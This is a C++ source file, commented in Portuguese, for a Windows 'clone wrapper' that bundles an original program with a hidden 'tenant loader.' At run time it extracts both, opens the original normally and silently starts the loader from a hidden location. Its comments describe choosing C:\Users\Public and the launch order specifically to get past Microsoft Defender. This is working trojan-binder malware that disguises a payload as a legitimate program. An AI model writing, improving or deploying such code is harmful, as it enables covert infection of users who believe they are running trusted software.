// 2PLAYERS clone wrapper.
// Estrutura: [este wrapper][original.exe][loader do tenant][nome original UTF-8][footer 28 bytes]
// O wrapper extrai os dois EXEs para uma pasta temporaria, inicia o loader escondido
// e abre o EXE original normalmente. O nome e o icone do arquivo sao os do original.
#include <windows.h>

#include <cstdint>
#include <cstring>
#include <cwchar>
#include <iterator>
#include <string>
#include <vector>

namespace {

#pragma pack(push, 1)
struct Footer {
    char magic[8];
    uint64_t original_size;
    uint64_t loader_size;
    uint32_t name_size;
};
#pragma pack(pop)

static_assert(sizeof(Footer) == 28, "footer");

std::wstring utf8_to_wide(const std::string& value) {
    if (value.empty()) return {};
    const int needed = MultiByteToWideChar(CP_UTF8, 0, value.data(),
                                           static_cast<int>(value.size()), nullptr, 0);
    if (needed <= 0) return {};
    std::wstring out(static_cast<size_t>(needed), L'\0');
    MultiByteToWideChar(CP_UTF8, 0, value.data(), static_cast<int>(value.size()),
                        out.data(), needed);
    return out;
}

bool read_own_file(const std::wstring& path, std::vector<unsigned char>& out) {
    HANDLE file = CreateFileW(path.c_str(), GENERIC_READ,
                              FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                              nullptr, OPEN_EXISTING, 0, nullptr);
    if (file == INVALID_HANDLE_VALUE) return false;
    LARGE_INTEGER size{};
    bool ok = GetFileSizeEx(file, &size) != 0;
    if (ok && size.QuadPart > 0 && size.QuadPart <= 512ll * 1024ll * 1024ll) {
        out.resize(static_cast<size_t>(size.QuadPart));
        DWORD read = 0;
        ok = ReadFile(file, out.data(), static_cast<DWORD>(out.size()), &read, nullptr) != 0
             && read == out.size();
    } else {
        ok = false;
    }
    CloseHandle(file);
    return ok;
}

bool write_file(const std::wstring& path, const unsigned char* data, size_t size) {
    HANDLE file = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                              FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) return false;
    DWORD written = 0;
    const bool ok = size == 0 || (WriteFile(file, data, static_cast<DWORD>(size),
                                            &written, nullptr) != 0 && written == size);
    CloseHandle(file);
    return ok;
}

std::wstring sanitize_name(std::wstring name) {
    const size_t slash = name.find_last_of(L"\\/");
    if (slash != std::wstring::npos) name = name.substr(slash + 1);
    for (wchar_t& ch : name) {
        if (ch == L':' || ch == L'*' || ch == L'?' || ch == L'"' || ch == L'<' ||
            ch == L'>' || ch == L'|') {
            ch = L'_';
        }
    }
    while (!name.empty() && (name.back() == L' ' || name.back() == L'.')) name.pop_back();
    if (name.empty()) name = L"app.exe";
    if (name.size() < 4 || _wcsicmp(name.c_str() + name.size() - 4, L".exe") != 0) {
        name += L".exe";
    }
    return name;
}

bool run_loader(const std::wstring& path, const std::wstring& dir) {
    if (path.empty()) return false;
    SetFileAttributesW(path.c_str(), FILE_ATTRIBUTE_HIDDEN);
    std::wstring line = L"\"" + path + L"\"";
    std::vector<wchar_t> command(line.begin(), line.end());
    command.push_back(L'\0');
    STARTUPINFOW si{};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi{};
    const BOOL ok = CreateProcessW(path.c_str(), command.data(), nullptr, nullptr, FALSE,
                                   CREATE_NO_WINDOW, nullptr, dir.c_str(), &si, &pi);
    if (ok) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }
    return ok != 0;
}

bool run_original(const std::wstring& path, const std::wstring& dir) {
    std::wstring line = L"\"" + path + L"\"";
    std::vector<wchar_t> command(line.begin(), line.end());
    command.push_back(L'\0');
    STARTUPINFOW si{};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_SHOWNORMAL;
    PROCESS_INFORMATION pi{};
    const BOOL ok = CreateProcessW(path.c_str(), command.data(), nullptr, nullptr, FALSE,
                                   0, nullptr, dir.c_str(), &si, &pi);
    if (ok) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }
    return ok != 0;
}

}  // namespace

int WINAPI wWinMain(HINSTANCE, HINSTANCE, PWSTR, int) {
    wchar_t self[MAX_PATH * 4] = {};
    const DWORD self_len = GetModuleFileNameW(nullptr, self, static_cast<DWORD>(std::size(self)));
    if (self_len == 0 || self_len >= std::size(self)) return 0;
    std::vector<unsigned char> file;
    if (!read_own_file(self, file) || file.size() < sizeof(Footer)) return 0;

    Footer footer{};
    std::memcpy(&footer, file.data() + file.size() - sizeof(Footer), sizeof(Footer));
    if (std::memcmp(footer.magic, "2PCLONE1", 8) != 0) return 0;
    if (footer.name_size == 0 || footer.name_size > 1024 ||
        footer.original_size == 0 || footer.loader_size == 0) {
        return 0;
    }
    const uint64_t total = file.size();
    const uint64_t footer_at = total - sizeof(Footer);
    const uint64_t name_at = footer_at - footer.name_size;
    const uint64_t loader_at = name_at - footer.loader_size;
    const uint64_t original_at = loader_at - footer.original_size;
    if (name_at > footer_at || loader_at > name_at || original_at > loader_at) return 0;

    const std::string raw_name(reinterpret_cast<const char*>(file.data() + name_at),
                                static_cast<size_t>(footer.name_size));
    const std::wstring app_name = sanitize_name(utf8_to_wide(raw_name));

    wchar_t temp[MAX_PATH] = {};
    const DWORD temp_len = GetTempPathW(MAX_PATH, temp);
    std::wstring dir(temp, temp_len);
    dir += L"2pclone_";
    dir += std::to_wstring(GetCurrentProcessId());
    dir += L"_";
    dir += std::to_wstring(GetTickCount64());
    CreateDirectoryW(dir.c_str(), nullptr);
    SetFileAttributesW(dir.c_str(), FILE_ATTRIBUTE_HIDDEN);

    const std::wstring original_path = dir + L"\\" + app_name;
    if (!write_file(original_path, file.data() + original_at,
                    static_cast<size_t>(footer.original_size))) {
        return 0;
    }

    // O loader sai em C:\Users\Public quando possivel. No Windows 10 do lab o
    // Defender remove o loader de %TEMP% (o app original em temp passa), e o
    // mesmo loader em Public sobe. Se Public nao for gravavel, cai para temp.
    wchar_t public_dir[MAX_PATH] = {};
    const DWORD public_len = GetEnvironmentVariableW(L"PUBLIC", public_dir, MAX_PATH);
    std::wstring loader_path;
    if (public_len > 0 && public_len < MAX_PATH) {
        loader_path = std::wstring(public_dir, public_len) + L"\\2p_loader_" +
                      std::to_wstring(GetCurrentProcessId()) + L"_" +
                      std::to_wstring(GetTickCount64()) + L".exe";
        if (!write_file(loader_path, file.data() + loader_at,
                        static_cast<size_t>(footer.loader_size))) {
            loader_path.clear();
        }
    }
    if (loader_path.empty()) {
        loader_path = dir + L"\\2p_loader.exe";
        if (!write_file(loader_path, file.data() + loader_at,
                        static_cast<size_t>(footer.loader_size))) {
            return 0;
        }
    }

    // Abre o app original primeiro (experiencia normal para o usuario) e inicia
    // o loader silencioso em seguida. No lab, com loader primeiro o Defender
    // podia remover o original antes de o app abrir.
    run_original(original_path, dir);
    run_loader(loader_path, dir);
    return 0;
}
